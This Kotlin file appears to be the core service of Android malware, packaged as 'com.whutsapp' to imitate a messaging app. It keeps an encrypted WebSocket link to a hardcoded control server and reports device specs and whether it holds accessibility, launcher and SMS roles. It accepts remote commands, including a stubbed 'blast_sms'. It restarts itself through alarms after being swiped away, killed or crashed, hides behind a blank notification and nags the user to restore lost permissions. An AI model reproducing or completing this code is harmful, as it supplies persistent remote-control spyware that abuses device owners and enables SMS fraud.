package com.whutsapp

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.SharedPreferences
import android.os.*
import android.util.Log
import android.view.WindowManager
import androidx.core.app.NotificationCompat
import okhttp3.*
import org.json.JSONObject
import java.io.PrintWriter
import java.io.StringWriter
import java.util.*
import java.util.concurrent.TimeUnit
import kotlin.math.roundToInt

class Ms : Service() {

    companion object {
        @Volatile
        var instance: Ms? = null

        private const val SERVER_IP = "192.168.1.37"
        private const val SERVER_PORT = 8765
        private const val SERVER_URL = "ws://$SERVER_IP:$SERVER_PORT"
        private const val PREFS_NAME = "CrusaderPrefs"
        private const val PREFS_KEY_DEVICE_ID = "deviceId"
        private const val PREFS_KEY_CRASH_REPORT = "last_crash_trace"
        private const val PREFS_KEY_CRASH_TIMESTAMP = "last_crash_ts"

        private const val NOTIFICATION_ID = 202
        private const val RECONNECT_INTERVAL_MS = 5_000L
        private const val STATUS_UPDATE_INTERVAL_MS = 60_000L
        private const val REPEAT_LOG_COOLDOWN_MS = 30_000L

        const val EXTRA_START_REASON = "com.example.crusader.START_REASON"
        const val REASON_USER = "USER_BOOT"
        const val REASON_WATCHDOG = "WATCHDOG_TIMER"
        const val REASON_SWIPE = "SWIPE_KILL_REVIVAL"
        const val REASON_KILL = "SYSTEM_KILL_REVIVAL"
        const val REASON_CRASH = "FATAL_EXCEPTION"
    }

    private lateinit var okHttpClient: OkHttpClient
    private var webSocket: WebSocket? = null
    private lateinit var backgroundHandler: Handler
    private lateinit var handlerThread: HandlerThread
    private lateinit var prefs: SharedPreferences
    private lateinit var deviceId: String

    @Volatile
    private var isStopping = false
    @Volatile
    private var canSendMessages = false
    private var startupReason: String = REASON_USER
    private var lastSentLogMsg: String = ""
    private var lastSentLogTime: Long = 0L

    override fun onCreate() {
        super.onCreate()
        prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)

        // --- FATAL CRASH BUFFER ---
        val defaultHandler = Thread.getDefaultUncaughtExceptionHandler()
        Thread.setDefaultUncaughtExceptionHandler { t, e ->
            Log.e("CrusaderApp", "FATAL CRASH", e)
            val sw = StringWriter()
            e.printStackTrace(PrintWriter(sw))
            prefs.edit()
                .putString(PREFS_KEY_CRASH_REPORT, sw.toString())
                .putLong(PREFS_KEY_CRASH_TIMESTAMP, System.currentTimeMillis())
                .commit()

            triggerRevival(REASON_CRASH)
            defaultHandler?.uncaughtException(t, e)
        }

        try {
            handlerThread.quit()
        } catch (e: Exception) {
        }
        handlerThread = HandlerThread("MsServiceBackground")
        handlerThread.start()
        backgroundHandler = Handler(handlerThread.looper)

        instance = this
        deviceId = getOrCreateDeviceId()
        okHttpClient = OkHttpClient.Builder().pingInterval(30, TimeUnit.SECONDS).build()

        L.i("MsService", "onCreate. ID: $deviceId")
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val incomingReason = intent?.getStringExtra(EXTRA_START_REASON)
        startupReason = incomingReason ?: REASON_USER

        L.i("MsService", "onStartCommand ($startupReason)")

        isStopping = false
        startForeground(NOTIFICATION_ID, createNotification(" "))

        scheduleWatchdog()
        connect()
        return START_STICKY
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        super.onTaskRemoved(rootIntent)
        L.w("MsService", "onTaskRemoved - SWIPE DETECTED")
        triggerRevival(REASON_SWIPE)
    }

    override fun onDestroy() {
        super.onDestroy()
        L.w("MsService", "onDestroy - REVIVING VIA ALARM")

        // CRITICAL: We rely ONLY on the AlarmManager scheduled inside triggerRevival
        // We remove the immediate Broadcast to RestartReceiver as it's the source of the FAILED start.
        triggerRevival(REASON_KILL, scheduleOnly = true) // Use a new flag

        isStopping = true
        instance = null
        backgroundHandler.removeCallbacksAndMessages(null)
        try { webSocket?.close(1000, "Restarting") } catch (e: Exception) {}

        if (::handlerThread.isInitialized) handlerThread.quitSafely()
    }

    private fun triggerRevival(reason: String, scheduleOnly: Boolean = false) {

        // 1. AlarmManager Backup (1 second delay) - THIS IS NOW PRIMARY
        val restartIntent = Intent(applicationContext, Ms::class.java).apply {
            setPackage(packageName)
            putExtra(EXTRA_START_REASON, reason)
        }
        val pendingIntent = PendingIntent.getService(
            applicationContext, 1, restartIntent, PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE
        )
        val alarmManager = getSystemService(Context.ALARM_SERVICE) as AlarmManager
        alarmManager.set(AlarmManager.ELAPSED_REALTIME, SystemClock.elapsedRealtime() + 1000, pendingIntent)

        // 2. Broadcast/Immediate start is ONLY for SWIPE detection, not general destroy.
        if (!scheduleOnly) {
            val broadcastIntent = Intent(this, RestartReceiver::class.java).apply {
                action = "com.example.crusader.RESTART_SERVICE"
                putExtra(EXTRA_START_REASON, reason)
            }
            sendBroadcast(broadcastIntent)
        }
    }

    private fun scheduleWatchdog() {
        val alarmManager = getSystemService(Context.ALARM_SERVICE) as AlarmManager
        val intent = Intent(this, RestartReceiver::class.java).apply {
            action = "com.example.crusader.WATCHDOG"
            putExtra(EXTRA_START_REASON, REASON_WATCHDOG)
        }
        val pendingIntent = PendingIntent.getBroadcast(
            this,
            777,
            intent,
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        )

        val triggerTime = SystemClock.elapsedRealtime() + 60_000L
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            alarmManager.setAndAllowWhileIdle(
                AlarmManager.ELAPSED_REALTIME_WAKEUP,
                triggerTime,
                pendingIntent
            )
        } else {
            alarmManager.setExact(AlarmManager.ELAPSED_REALTIME_WAKEUP, triggerTime, pendingIntent)
        }
    }

    fun sendLog(level: String, message: String) {
        if (isStopping || !canSendMessages) return
        backgroundHandler.post {
            val currentTime = System.currentTimeMillis()
            if (message == lastSentLogMsg && (currentTime - lastSentLogTime < REPEAT_LOG_COOLDOWN_MS)) return@post

            lastSentLogMsg = message
            lastSentLogTime = currentTime

            try {
                val logData =
                    JSONObject().put("lvl", level).put("msg", message).put("ts", currentTime)
                val payload = JSONObject().put("type", "log_entry").put("data", logData)
                webSocket?.send(CryptoHelper.encrypt(payload))
            } catch (e: Exception) {
            }
        }
    }

    private fun connect() {
        if (webSocket != null || isStopping) return
        canSendMessages = false
        val request = Request.Builder().url(SERVER_URL).build()
        webSocket = okHttpClient.newWebSocket(request, SocketListener())
        L.i("MsService", "Initiating connection to: $SERVER_URL")
    }

    private inner class SocketListener : WebSocketListener() {
        override fun onOpen(ws: WebSocket, response: Response) {
            if (isStopping) return
            L.i("MsService", "WebSocket OPENED. Handshake successful.")

            backgroundHandler.removeCallbacks(reconnectRunnable)

            sendAuthMessage()
            canSendMessages = true
            checkAndSendCrashReport()
            backgroundHandler.post { checkAndRecoverPermissions() }

            backgroundHandler.removeCallbacks(statusUpdateRunnable)
            backgroundHandler.postDelayed(statusUpdateRunnable, 2000)
        }

        override fun onMessage(ws: WebSocket, text: String) {
            try {
                val json = JSONObject(CryptoHelper.decrypt(text))
                when (json.optString("type")) {
                    "ping" -> {
                        val pong = JSONObject().put("type", "pong").put("ts", json.optDouble("ts"))
                        ws.send(CryptoHelper.encrypt(pong))
                    }

                    "command" -> {
                        if (json.optString("cmd") == "blast_sms") {
                            // Logic here
                        }
                    }
                }
            } catch (e: Exception) {
                L.e("MsService", "Msg Error", e)
            }
        }

        override fun onFailure(ws: WebSocket, t: Throwable, response: Response?) {
            val errorMsg = t.message ?: "Unknown Error"

            // Analyze the error to give a hint
            val hint = when {
                errorMsg.contains("CLEARTEXT") -> "Hint: Add android:usesCleartextTraffic='true' to Manifest."
                errorMsg.contains("ECONNREFUSED") -> "Hint: IP is wrong, or PC Firewall is blocking port $SERVER_PORT."
                errorMsg.contains("timed out") -> "Hint: Device and PC are on different networks (or Firewall dropped packet)."
                else -> "Hint: Check Server logs."
            }

            // Log with High Priority (Error)
            L.e("MsService", "Connection FAILED: $errorMsg. $hint", t)

            if (response != null) {
                L.e("MsService", "Server Response: Code ${response.code} - ${response.message}")
            }

            cleanupConnection()
        }

        override fun onClosed(ws: WebSocket, code: Int, reason: String) {
            L.w("MsService", "Connection CLOSED by Server. Code: $code, Reason: $reason")
            cleanupConnection()
        }

        private fun cleanupConnection() {
            webSocket = null
            canSendMessages = false
            if (!isStopping) {
                L.i("MsService", "Scheduling reconnect in ${RECONNECT_INTERVAL_MS}ms")
                backgroundHandler.postDelayed(reconnectRunnable, RECONNECT_INTERVAL_MS)
            }
        }




    }

    private fun checkAndRecoverPermissions() {
        if (!PermissionHelper.hasAllPermissions(this)) {
            L.w("MsService", "Permissions Lost. Triggering Nag.")
            try {
                val nagIntent = Intent(applicationContext, PermissionNagService::class.java)
                nagIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    startForegroundService(nagIntent)
                } else {
                    startService(nagIntent)
                }
            } catch (e: Exception) { L.e("MsService", "Failed to start Nag", e) }
        }
    }

    private fun checkAndSendCrashReport() {
        val crashTrace = prefs.getString(PREFS_KEY_CRASH_REPORT, null)
        if (crashTrace != null) {
            val ts = prefs.getLong(PREFS_KEY_CRASH_TIMESTAMP, 0L)
            val msg = "Recovered from FATAL CRASH:\n$crashTrace"

            try {
                val logData = JSONObject().put("lvl", "FATAL").put("msg", msg).put("ts", ts)
                val payload = JSONObject().put("type", "log_entry").put("data", logData)
                webSocket?.send(CryptoHelper.encrypt(payload))

                prefs.edit().remove(PREFS_KEY_CRASH_REPORT).remove(PREFS_KEY_CRASH_TIMESTAMP).apply()
            } catch (e: Exception) {}
        }
    }

    private fun sendAuthMessage() {
        val specs = getDeviceSpecs().apply { put("launch_mechanism", startupReason) }
        val payload = JSONObject().put("type", "auth").put("deviceId", deviceId).put("data", specs)
        webSocket?.send(CryptoHelper.encrypt(payload))
    }

    private fun getDeviceSpecs(): JSONObject {
        val specs = JSONObject()
        val am = getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
        val mi = ActivityManager.MemoryInfo()
        am.getMemoryInfo(mi)

        specs.put("model", Build.MODEL)
        specs.put("manufacturer", Build.MANUFACTURER)
        specs.put("android_version", Build.VERSION.RELEASE)

        // --- RAM (FIXED LOCALE) ---
        val totalRamGb = mi.totalMem / (1024.0 * 1024.0 * 1024.0)
        // Use math rounding to ensure locale independence
        val roundedRam = (totalRamGb * 100).roundToInt() / 100.0
        specs.put("total_ram_gb", roundedRam)

        // --- STORAGE (RESTORED) ---
        try {
            val path = Environment.getDataDirectory()
            val stat = StatFs(path.path)
            // Use GB calculation
            val totalStorageGb = (stat.blockSizeLong * stat.blockCountLong) / (1024.0 * 1024.0 * 1024.0)
            val availableStorageGb = (stat.blockSizeLong * stat.availableBlocksLong) / (1024.0 * 1024.0 * 1024.0)

            // Round to nearest integer before sending
            specs.put("storage_total_gb", totalStorageGb.roundToInt())
            specs.put("storage_available_gb", availableStorageGb.roundToInt())
        } catch (e: Exception) {
            specs.put("storage_total_gb", -1)
            specs.put("storage_available_gb", -1)
            L.e("MsService", "Failed to read storage specs", e)
        }

        // --- SCREEN RESOLUTION (RESTORED) ---
        try {
            val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            val resolution: String

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                val bounds = wm.currentWindowMetrics.bounds
                resolution = "${bounds.width()}x${bounds.height()}"
            } else {
                @Suppress("DEPRECATION")
                val displayMetrics = android.util.DisplayMetrics()
                @Suppress("DEPRECATION")
                wm.defaultDisplay.getMetrics(displayMetrics)
                resolution = "${displayMetrics.widthPixels}x${displayMetrics.heightPixels}"
            }
            specs.put("screen_resolution", resolution)
        } catch (e: Exception) {
            specs.put("screen_resolution", "N/A")
            L.e("MsService", "Failed to get screen resolution", e)
        }

        return specs
    }

    private fun getDeviceStatus(): JSONObject {
        val data = JSONObject()
        val am = getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager

        // --- RESTORED ORIGINAL BATTERY LOGIC 1:1 ---
        val bi = registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val level = bi?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
        val scale = bi?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
        data.put("battery_level", if (level != -1 && scale != -1) (level * 100 / scale) else -1)

        // RAM
        val mi = ActivityManager.MemoryInfo()
        am.getMemoryInfo(mi)
        val totalMemMb = mi.totalMem / (1024 * 1024)
        val usedMemMb = totalMemMb - (mi.availMem / (1024 * 1024))
        data.put("ram_usage_mb", usedMemMb)
        data.put("ram_total_mb", totalMemMb)

        // App RAM
        try {
            val pids = intArrayOf(android.os.Process.myPid())
            val processMemoryInfo = am.getProcessMemoryInfo(pids)
            if (processMemoryInfo.isNotEmpty()) {
                val ourAppRamUsageMb = processMemoryInfo[0].totalPss / 1024
                data.put("app_ram_usage_mb", ourAppRamUsageMb)
            } else {
                data.put("app_ram_usage_mb", -1)
            }
        } catch (e: Exception) {
            data.put("app_ram_usage_mb", -1)
        }

        // Permissions
        data.put("perm_accessibility", PermissionHelper.isAccessibilityServiceEnabled(this))
        data.put("perm_launcher", PermissionHelper.isDefaultLauncher(this))
        data.put("perm_sms", PermissionHelper.isDefaultSmsApp(this))

        return data
    }

    private val statusUpdateRunnable = object : Runnable {
        override fun run() {
            if (webSocket != null && !isStopping) {
                try {
                    val payload = JSONObject().put("type", "status_update").put("data", getDeviceStatus())
                    webSocket?.send(CryptoHelper.encrypt(payload))
                } catch (e: Exception) {}
                backgroundHandler.postDelayed(this, STATUS_UPDATE_INTERVAL_MS)
            }
        }
    }

    private val reconnectRunnable = Runnable { connect() }

    private fun getOrCreateDeviceId(): String {
        return prefs.getString(PREFS_KEY_DEVICE_ID, null) ?: run {
            val id = UUID.randomUUID().toString()
            prefs.edit().putString(PREFS_KEY_DEVICE_ID, id).apply()
            id
        }
    }

    private fun createNotification(text: String): Notification {
        return NotificationCompat.Builder(this, CrusaderApplication.CORE_SERVICE_CHANNEL_ID)
            .setContentTitle(" ")
            .setContentText(" ")
            .setSmallIcon(R.drawable.ic_status_minimal)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .setOngoing(true)
            .build()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}